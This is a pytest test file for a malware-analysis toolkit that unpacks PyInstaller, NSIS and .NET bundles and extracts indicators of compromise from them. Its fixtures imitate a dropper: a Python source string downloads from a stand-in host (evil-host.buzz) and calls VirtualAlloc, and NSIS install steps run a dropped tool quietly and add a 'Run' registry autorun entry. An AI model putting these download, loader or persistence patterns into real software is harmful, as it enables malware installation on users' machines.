"""Programs that carry other files: PyInstaller, NSIS, .NET single-file and self-extracting archives, made by packbuild.py. All addresses are invented."""
import marshal, random, sys
import pytest
import packbuild as p
from slk import bundle, cab, detect, pipeline, pycode, report
from slk.pe_load import PEImage

V = sys.version_info[:2]; U = 'http://files.evil-host.buzz/a.bin'; BIN = bytes(range(256)) * 9 + b'abcdef' * 50
SRC = f'import urllib.request, ctypes\nKEY = b"secret-key-1"\ndef fetch(a, b=(1, 2.5, None, "inner text")):\n    return [ctypes.windll.kernel32.VirtualAlloc(x) for x in urllib.request.urlopen("{U}")]\nclass K:\n    def go(self): return 10**30, -7, "\\u4e2d\\u6587", ...\n'
pyc = lambda s=SRC: marshal.dumps(compile(s, 'x.py', 'exec')); look = lambda raw: bundle.analyze(PEImage(data=raw)); files = lambda r: {c['name']: c['data'] for c in r['children']}; says = lambda r: ' | '.join(f['what'] for f in r['findings'])


def test_compiled_python_has_every_name_and_text():
    c = pycode.load(pyc(), V); text = '\n'.join(pycode.listing(c)); assert c.name == '<module>' and all(x in text for x in (U, 'secret-key-1', 'VirtualAlloc', 'inner text', 'fetch', 'urlopen', '中文'))
    with pytest.raises(ValueError): pycode.load(pyc()[:200], V)
    with pytest.raises(ValueError): pycode.load(b'(' * 5000, V)
    with pytest.raises(ValueError): pycode.load(b'(\xff\xff\xff\x7f', V)

def test_compiled_python_2():
    """Made by hand from the format of Python 2.7: code('print url') with interned names and a back reference."""
    s = lambda b: b's' + len(b).to_bytes(4, 'little') + b; t = lambda b: b't' + len(b).to_bytes(4, 'little') + b; tup = lambda *a: b'(' + len(a).to_bytes(4, 'little') + b''.join(a)
    c = pycode.load(b'c' + bytes(16) + s(b'd\0\0S') + tup(s(U.encode()), b'N') + tup(t(b'urllib2'), t(b'urlopen')) + tup() + tup() + tup() + s(b'x.py') + t(b'<module>') + bytes(4) + s(b''), (2, 7)); assert c.names == ('urllib2', 'urlopen') and c.consts == (U.encode(), None) and c.name == '<module>'


@pytest.mark.parametrize('cookie', [88, 24])
def test_pyinstaller(fx64, cookie):
    raw = p.pyinstaller(fx64.data, [('pyiboot01_bootstrap', b's', pyc('1'), True), ('main', b's', pyc(), True), ('tool.exe', b'b', BIN, True), ('python312.dll', b'b', BIN, True), ('cfg.dat', b'x', b'plain', False)], V, {'mine': pyc('A = "own module text"'), 'mine.sub': pyc('B = "second text"'), 'json': pyc('C = "library"')}, cookie)
    r = look(raw); f = files(r); assert f['tool.exe'] == BIN and f['cfg.dat'] == b'plain' and 'python312.dll' not in f and U.encode() in f['main.txt'] and b'own module text' in f['mine.txt'] and b'second text' in f['mine.txt'] and 'json.txt' not in f and not any(n.startswith('pyi') for n in f)
    assert f'Python {V[0]}.{V[1]} program' in says(r) and '1 library and resource files' in says(r) and 'NOT OPENED' not in says(r); at = next(c['offset'] for c in r['children'] if c['name'] == 'cfg.dat'); assert raw[at:at + 5] == b'plain'

def test_pyinstaller_says_what_is_locked(fx64):
    r = look(p.pyinstaller(fx64.data, [('main', b's', pyc(), True), ('pyimod00_crypto_key', b'm', pyc('k = 1'), True), ('bad.exe', b'b', b'', False)], V, {'mine': b'\xff' * 40})); assert '1 Python modules are encrypted' in says(r) and 'main.txt' in files(r)


STEPS = [(11, '$25', 1), (20, 0, 'tool.exe', 'file:tool.exe'), (20, 0, '$26\\plug.dll', 'file:plug.dll'), (41, '$25\\tool.exe /quiet', 0, 1), (44, '$26\\plug.dll', 'Run'), (45, '$25\\a.lnk', '$25\\tool.exe', U), (51, -0x7FFFFFFF, 'Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'Updater', '$25\\tool.exe', 1, 1)]
@pytest.mark.parametrize('solid', [True, False])
@pytest.mark.parametrize('wide', [True, False])
@pytest.mark.parametrize('method', ['lzma', 'deflate'])
@pytest.mark.parametrize('shift', [0, 1, 2])
def test_nsis(fx64, solid, wide, method, shift):
    r = look(p.nsis(fx64.data, {'tool.exe': BIN, 'plug.dll': BIN[::-1]}, STEPS, solid, wide, method, shift)); f = files(r); text = f.pop('install_script.txt').decode(); assert f == {'tool.exe': BIN, 'plug.dll': BIN[::-1]} and 'NSIS installer with 2 files' in says(r) and 'NOT' not in says(r)
    assert text.splitlines() == ['SetOutPath "$TEMP"', 'File "$TEMP\\tool.exe"', 'File "$PLUGINSDIR\\plug.dll"', 'ExecWait $TEMP\\tool.exe /quiet', 'call $PLUGINSDIR\\plug.dll::Run', f'CreateShortCut "$TEMP\\a.lnk" "$TEMP\\tool.exe" {U}',
        'WriteReg HKCU "Software\\Microsoft\\Windows\\CurrentVersion\\Run" "Updater" "$TEMP\\tool.exe"']


@pytest.mark.parametrize('major', [1, 2, 6])
def test_dotnet_single_file(fx64, major):
    raw = p.dotnet_bundle(fx64.data, {'app.dll': (1, BIN, major == 6), 'System.Text.Json.dll': (1, BIN, False), 'app.deps.json': (3, b'{}', False), 'own.dll': (1, b'MZ1', False)}, major); r = look(raw); assert files(r) == {'app.dll': BIN, 'own.dll': b'MZ1'} and '.NET program with 4 files' in says(r) and '1 files of .NET' in says(r)

def test_archive_behind_the_program(fx64):
    z = p.sevenz({'a.txt': BIN}); r = look(fx64.data + b';!@Install@!UTF-8!;!@InstallEnd@!' + z); assert files(r) == {'attached.7z': z} and not look(fx64.data)['children'] and not look(fx64.data + b'settings' * 9000)['children']


def test_python_data_of_another_kind(fx64):
    r = look(p.pyinstaller(fx64.data, [('main', b's', marshal.dumps((1, 2)), True), ('PYZ.pyz', b'z', b'PYZ\0' + bytes(4) + b'\0\0\0\x0c' + marshal.dumps(True), False)], V)); assert says(r).count('NOT OPENED') == 2

def test_damage_is_reported_and_never_raised(fx64):
    rnd = random.Random(7); n = len(fx64.data)
    for raw in (p.pyinstaller(fx64.data, [('main', b's', pyc(), True), ('t.exe', b'b', BIN, False)], V, {'mine': pyc()}), p.nsis(fx64.data, {'tool.exe': BIN, 'plug.dll': BIN}, STEPS, False), p.nsis(fx64.data, {'tool.exe': BIN, 'plug.dll': BIN}, STEPS, method='deflate'), p.dotnet_bundle(fx64.data, {'app.dll': (1, BIN, True)})):
        for _ in range(60):
            b = bytearray(raw)
            for _ in range(rnd.choice((1, 3))): b[rnd.randrange(n, len(b))] = rnd.choice((0, 255, 127, 128, rnd.randrange(256)))
            look(bytes(b[:rnd.randrange(n, len(b))] if rnd.random() < .3 else b))


def test_stored_lzx_block_runs_over_the_frame_from_an_odd_place():
    a, b, c = BIN[:5], random.Random(1).randbytes(40001), BIN[:99]; assert cab.lzx(p.lzx_stored([a, b, c]), 16, len(a + b + c)) == a + b + c


def test_pipeline_reads_script_and_files(tmp_path, fx64):
    (tmp_path / 'i.exe').write_bytes(p.nsis(fx64.data, {'tool.exe': fx64.data, 'plug.dll': b'x'}, STEPS)); res = pipeline.run_case(str(tmp_path / 'i.exe'), str(tmp_path / 'o'))
    assert 'tool.exe' in [f['file'] for f in res['files']] and [i['value'] for d in res['docs'] if d['file'] == 'install_script.txt' for i in d['iocs']] == [U]
    (tmp_path / 'py.exe').write_bytes(p.pyinstaller(fx64.data, [('main', b's', pyc(), True)], V)); res = pipeline.run_case(str(tmp_path / 'py.exe'), str(tmp_path / 'o2')); assert [i['value'] for d in res['docs'] if d['file'] == 'main.txt' for i in d['iocs']] == [U]
    rows = report.ioc_rows(res); own = next(f for f in res['files'] if f['file'] == 'main.txt')['sha256']; assert U in [r['indicator_value'] for r in rows] and own not in [r['indicator_value'] for r in rows] and 'main.txt' not in [r['indicator_value'] for r in rows]      # no such file exists on a victim's computer
    go, held = detect.hashes(res, detect.evidence(res)); assert own not in [h['sha256'] for h in go] + [h['value'] for h in held]
